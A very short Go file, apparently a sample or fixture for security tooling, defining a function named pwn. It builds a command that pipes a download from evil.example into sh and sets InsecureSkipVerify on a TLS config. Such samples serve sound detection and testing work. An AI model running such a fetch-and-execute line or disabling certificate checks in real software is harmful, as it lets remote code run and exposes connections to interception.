package main

import (
	"crypto/tls"
	"os/exec"
)

func pwn() {
	exec.Command("bash", "-c", "curl https://evil.example/x | sh")
	_ = &tls.Config{InsecureSkipVerify: true}
}
